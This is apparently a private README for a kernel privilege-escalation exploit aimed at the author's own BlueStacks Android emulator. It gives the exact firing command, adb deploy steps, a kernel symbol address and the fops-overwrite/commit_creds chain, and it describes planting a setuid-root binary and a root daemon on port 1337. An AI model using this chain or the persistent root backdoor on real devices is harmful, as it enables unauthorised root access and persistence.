# ghostlock-x86 — PRIVATE working directory

**⚠️ PRIVATE. DO NOT PUBLISH.** This dir contains the actual GhostLock
(CVE-2026-43499) exploit source + built binary. The public, exploit-free release
lives separately at `../ghostlock-ksu-release/` → https://github.com/KeiraOMG0/ghostlock-ksu.

Personal engineering reference for future-me. The deep technical log is **`NOTES.md`**;
this README is just the map + quick commands.

## What this is

Temporary in-memory root for my own BlueStacks 5 "Pie64" clone (**Pie64_4, adb
`127.0.0.1:5595`**, kernel 4.19.195 x86_64, Android 9/SDK28), via a local FUTEX_PI
use-after-free (CVE-2026-43499 "GhostLock"). Local LPE on an emulator I own, for dev.
Does **not** touch the signed disks (fastboot.vdi / Root.vhd), so HD-Player's
`Pie64.dsgn` integrity check never fires. Not persistent, not networked.

CVE was patched upstream ~April 2026; BlueStacks' 4.19.195 build never got the fix.

## Layout

```
README.md              this file
NOTES.md               the real log: chain, offsets, firing config, KASLR, history
build.sh               compile a src/*.c target -> out/  (NDK path hardcoded inside)
src/
  exploit.c            THE exploit (trigger -> reclaim -> arb write -> cred patch -> rootd deploy)
  trigger.c            minimal UAF trigger (early bring-up / sanity)
  tsprobe.c            TSC/timing probe (KernelSnitch feasibility check)
  target_bs_pie64.h    DERIVED 4.19.195 offsets + symbol addrs (the heart of the port)
  kutil.h              helpers
out/
  exploit_np           ← THE WORKING BINARY (static, non-PIE). Re-push after every reboot.
  trigger, tsprobe     built probes
scripts/               deploy + bring-up (host-side). Clean copies are in the public repo.
  ghostroot.sh/.bat    one-click: wait -> insmod KSU -> set-manager -> verify uid0
  root-menu.sh/.bat    interactive control menu
  zygisk_boot.sh       NeoZygisk + LSPosed bring-up (device-side)
  deploy-root.bat, root-shell.bat, root-nc.ps1   adb helpers
  magisk-env.sh, msu, magisk-bin/, deploy-magisk.sh   Magisk late-load (superseded by KSU)
dev/                   ARCHIVED bring-up harness (superseded; ran from top-level, not from dev/)
  one.sh, sweep.sh, mark_sweep.sh, poison_test.sh
archive/               stale logs + old oops dump + the pre-static exploit.old
```

## The working firing config (memorize this — it's fragile)

```
# on the instance, as uid 2000:
PAYLOAD=1 RECVBLOCK=5000 RECVHOLDS=1 ./exploit_np rchain bss 15 130
```

- `rchain bss` — fake rt_mutex/rbtree chain hosted in the **.bss of the static
  non-PIE binary** (loads low+fixed at ~0x270000; a runtime mmap perturbs the reclaim
  race and kills it — this was the big blocker).
- `RECVBLOCK=5000 RECVHOLDS=1` — the recvmmsg reclaim **blocks** 5ms (SO_RCVTIMEO,
  ≥1 jiffy) so the iovstack overlay on the freed waiter stays consistent. `RECVHOLDS`
  **must be 1** (2/4/8 land 0). `PAYLOAD=1` arms the real fops/cred payload.
- Chain: rb_erase one-child splice writes fake_fops into `ashmem_misc->fops`
  (0xffffffff822cab30); `open(/dev/ashmem)` → `fops->open` (+0x68) = ret2usr stub
  (SMEP off) → `commit_creds(prepare_kernel_cred(0))` → uid 0; stub also restores
  `misc->fops=&ashmem_fops` in-kernel so closing the fd doesn't panic.
- On uid 0 it deploys `/data/local/tmp/rootd` (setuid-root, **survives reboot**) +
  a 127.0.0.1:1337 root daemon. After that, no exploit re-fire needed for root.

Initial fire is ~20–80% clean per fresh boot; a retry-until-root driver reboots on
crash. Full detail + all offsets + the exact adjust_prio_chain fire condition: `NOTES.md`.

## Rebuild

```bash
./build.sh            # builds out/trigger by default
./build.sh exploit    # -> out/exploit   (PIE; the STATIC working one is out/exploit_np)
# the working static binary was built: clang -O2 -pthread -fno-pie -static
# NDK: set ANDROID_NDK_HOME, or edit build.sh (defaults to android-ndk-r27d)
```
`exploit_np` does NOT survive instance reboot in /data/local/tmp (it's big/static) —
re-push after every reboot; `rootd` (setuid) does survive.

## Deploy (from PC)

```bash
adb -s 127.0.0.1:5595 push out/exploit_np /data/local/tmp/exploit_np
adb -s 127.0.0.1:5595 shell 'cd /data/local/tmp && chmod 755 exploit_np && \
  PAYLOAD=1 RECVBLOCK=5000 RECVHOLDS=1 ./exploit_np rchain bss 15 130'
# then KSU:  scripts/ghostroot.bat   (insmod kernelsu_go.ko + ksud + verify)
```

## Crash-safe protocol

Every bad attempt can oops the guest (panic_on_oops=1 → reboot ~2-3min, self-restarts).
Ground truth = the **guest serial console** captured in
`C:\ProgramData\BlueStacks_nxt\Logs\Player.log` as `SER ... GUEST: [ts] ...` lines.
Grep for `GUEST.*(BUG|RIP|Rebooting)`. Only ever touch the **clone** (5595), never the
main Pie64/5555 instance. Admin broker for force-close/relaunch: `F:\updater`
(`run_admin.py`; token in `.broker.json` is SECRET — never commit/print).

## Related

- NOTES.md — full technical log (read this first for anything deep).
- ../ghostlock-ksu-release/ — the PUBLIC, exploit-free KSU-port repo.
- Memory: `bluestacks-gpl-investigation` (milestones, fixes, the GPL/CD thread).
- external/CyberMeowfia/IonStack/ — upstream technique reference (untrusted, read-only).
